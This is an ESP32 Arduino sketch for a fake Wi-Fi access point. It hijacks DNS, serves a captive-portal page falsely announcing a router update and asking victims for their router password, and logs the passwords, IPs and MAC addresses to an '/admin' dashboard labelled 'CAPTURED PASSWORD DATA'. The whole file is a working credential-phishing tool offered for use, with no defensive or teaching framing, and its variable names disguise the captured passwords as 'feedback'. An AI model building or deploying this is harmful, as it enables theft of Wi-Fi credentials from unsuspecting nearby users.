#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>

#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEScan.h>
#include <BLEAdvertisedDevice.h>

#include <WiFi.h>
#include <DNSServer.h>
#include <WebServer.h>
#include "esp_wifi.h" // Needed for Layer 2 Live MAC tracking

// === CONFIGURATION ===
const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 4, 1);
DNSServer dnsServer;
WebServer server(80);

const char* ssid = "YOUR_ROUTER_PASSWORD"; // Simple, normal network name

// === DATABASE FOR TRACKING ACCEPTED USERS (Layer 3) ===
#define MAX_LOGS 30
struct ClientLog {
  String ip;
  String feedback; // 
  unsigned long timestamp;
};
ClientLog acceptedClients[MAX_LOGS];
int logCount = 0;

// === HELPER: GET ALL LIVE MACs (Layer 2 - 100% Error Free) ===
String getLiveConnectedMACs() {
  wifi_sta_list_t wifi_sta_list;
  esp_wifi_ap_get_sta_list(&wifi_sta_list);
  
  if (wifi_sta_list.num == 0) return "<span style='color:gray'>No devices physically connected.</span>";
  
  String macList = "";
  for (int i = 0; i < wifi_sta_list.num; i++) {
    char macStr[18];
    snprintf(macStr, sizeof(macStr), "%02X:%02X:%02X:%02X:%02X:%02X", 
             wifi_sta_list.sta[i].mac[0], wifi_sta_list.sta[i].mac[1], wifi_sta_list.sta[i].mac[2], 
             wifi_sta_list.sta[i].mac[3], wifi_sta_list.sta[i].mac[4], wifi_sta_list.sta[i].mac[5]);
    macList += "📡 MAC: <strong style='color:yellow;'>" + String(macStr) + "</strong><br>";
  }
  return macList;
}

// === THE CLEAN CAPTIVE PORTAL HTML PAGE ===
const char index_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Guest Wi-Fi Network</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f4f7f6; color: #333; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
        .container { background-color: #fff; padding: 40px 30px; border-radius: 12px; box-shadow: 0 8px 20px rgba(0,0,0,0.1); max-width: 350px; width: 90%; text-align: center; }
        .logo { font-size: 40px; margin-bottom: 10px; }
        h2 { color: #0056b3; margin-top: 0; font-size: 24px; }
        p { font-size: 14px; color: #666; line-height: 1.5; margin-bottom: 25px; }
        input[type="text"] { width: 100%; padding: 12px; margin-bottom: 20px; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 14px; transition: border-color 0.3s; }
        input[type="text"]:focus { border-color: #0056b3; outline: none; }
        .btn { background-color: #28a745; color: white; border: none; padding: 14px 20px; font-size: 16px; font-weight: bold; border-radius: 6px; cursor: pointer; width: 100%; transition: background-color 0.3s; }
        .btn:hover { background-color: #218838; }
        .footer { margin-top: 25px; font-size: 11px; color: #aaa; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">🌐</div>
        <h2>Router Wi-Fi</h2>
        <h2>System Upadating!<h2/>
        <p>Router Renew User Data...   Please Enter your Router Password.</p>
        
        <form action="/connect" method="GET">
            <input type="text" name="user_idea" placeholder="Enter your Password for conncetion..." required>
            <button type="submit" class="btn">Connect to Wi-Fi</button>
        </form>
        
        <div class="footer">By connecting, you agree to our standard Terms of Service.</div>
    </div>
</body>
</html>
)rawliteral";

// === SUCCESS PAGE ===
const char success_html[] PROGMEM = R"rawliteral(
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Connected</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f4f7f6; color: #333; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; text-align: center; }
        .container { background-color: #fff; padding: 40px; border-radius: 12px; box-shadow: 0 8px 20px rgba(0,0,0,0.1); }
        .check { font-size: 50px; color: #28a745; margin-bottom: 15px; }
        h2 { margin: 0 0 10px 0; color: #333; }
        p { color: #666; font-size: 15px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="check">✅</div>
        <h2>Connection Successful!</h2>
        <p>Thank you for your Time. You are now connected.</p>
    </div>
</body>
</html>
)rawliteral";

// === ROUTES ===

void handleRoot() {
  server.send(200, "text/html", index_html);
}

void handleConnect() {
  // Extract user's input from the text box
  String userInput = "No Input";
  if (server.hasArg("user_idea")) {
    userInput = server.arg("user_idea");
  }

  // 🚨 THE MAGIC: Track the IP and the Text they entered
  IPAddress clientIP = server.client().remoteIP();
  
  if(logCount < MAX_LOGS) {
      acceptedClients[logCount].ip = clientIP.toString();
      acceptedClients[logCount].feedback = userInput; // Save the text
      acceptedClients[logCount].timestamp = millis();
      logCount++;
      
      Serial.println("\n--- NEW GUEST CONNECTED ---");
      Serial.println("IP: " + clientIP.toString());
      Serial.println("Feedback: " + userInput);
      Serial.println("---------------------------\n");
  }

  // Send the success page back to the mobile phone
  server.send(200, "text/html", success_html);
}

// === 🚨 ADMIN DASHBOARD 🚨 ===
void handleAdmin() {
  String html = "<!DOCTYPE html><html><head><title>VORTEX ADMIN</title>";
  html += "<meta name='viewport' content='width=device-width, initial-scale=1.0'>";
  html += "<style>body{background:#000;color:#0f0;font-family:monospace;padding:20px;}";
  html += "table{width:100%;border-collapse:collapse;margin-top:10px;margin-bottom:20px;font-size:14px;}";
  html += "th,td{border:1px solid #0f0;padding:10px;text-align:left;}";
  html += "th{background:#0f0;color:#000;}";
  html += ".box{border:1px solid #0f0; padding:15px; background:#111; margin-bottom:20px;}";
  html += "h2{color:#ff0055; text-shadow:0 0 10px #ff0055;}</style></head><body>";
  
  html += "<h2>👁️ VORTEX ADMIN DASHBOARD</h2>";
  
  // Section 1: Live Physical MACs
  html += "<div class='box'>";
  html += "<h3 style='margin-top:0; color:#0ff;'>📡 LIVE PHYSICAL CONNECTIONS</h3>";
  html += "<p style='font-size:12px; color:gray;'>Devices connected to the ESP32 Wi-Fi antenna:</p>";
  html += getLiveConnectedMACs();
  html += "</div>";

  // Section 2: Authorized IPs & User Input
  html += "<div class='box'>";
  html += "<h3 style='margin-top:0; color:#0f0;'>✅ CAPTURED PASSWORD DATA</h3>";
  html += "<p style='font-size:12px; color:gray;'>Total Entries: <strong style='color:yellow;'>" + String(logCount) + "</strong></p>";
  
  html += "<table><tr><th>#</th><th>CLIENT IP</th><th>USER FEEDBACK / IDEA</th><th>UPTIME (s)</th></tr>";
  for(int i=0; i<logCount; i++){
      unsigned long sec = acceptedClients[i].timestamp / 1000;
      html += "<tr><td>" + String(i+1) + "</td>";
      html += "<td style='color:#0ff; font-weight:bold;'>" + acceptedClients[i].ip + "</td>";
      html += "<td style='color:yellow;'>" + acceptedClients[i].feedback + "</td>"; // Display User Text
      html += "<td>" + String(sec) + "</td></tr>";
  }
  html += "</table></div>";
  
  html += "<button onclick='location.reload()' style='padding:12px;background:#ff0055;color:#fff;border:none;font-weight:bold;width:100%;cursor:pointer;box-shadow:0 0 10px #ff0055;'>REFRESH DASHBOARD</button></body></html>";

  server.send(200, "text/html", html);
}

void handleNotFound() {
  // Redirect any background internet check to our captive portal
  server.sendHeader("Location", String("http://") + apIP.toString(), true);
  server.send(302, "text/plain", "");
}

void setup() {
  Serial.begin(115200);

  // Start Open Wi-Fi
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(apIP, apIP, IPAddress(255, 255, 255, 0));
  WiFi.softAP(ssid); 
  Serial.println("Guest Wi-Fi Started!");

  // Start DNS Hijacker
  dnsServer.start(DNS_PORT, "*", apIP);

  // Web Server Routes
  server.on("/", handleRoot);
  server.on("/connect", handleConnect);
  server.on("/admin", handleAdmin); // ADMIN ROUTE ENABLED
  
  // Mobile OS Captive Portal Triggers
  server.on("/hotspot-detect.html", handleRoot); 
  server.on("/generate_204", handleRoot); 

  server.onNotFound(handleNotFound);

  server.begin();
  Serial.println("DNS & Web Server Online.");
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
}